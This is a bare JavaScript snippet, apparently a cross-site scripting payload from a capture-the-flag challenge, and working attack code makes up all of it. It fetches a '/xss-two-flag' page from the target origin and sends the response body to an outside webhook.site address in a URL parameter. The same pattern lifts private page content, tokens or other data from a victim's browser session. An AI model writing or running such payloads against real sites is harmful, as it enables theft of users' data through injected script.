fetch('/xss-two-flag')
  .then(r => r.text())
  .then(d => fetch('https://webhook.site/e241ec65-7e3a-4861-b340-162aed86af98?f=' + encodeURIComponent(d)));
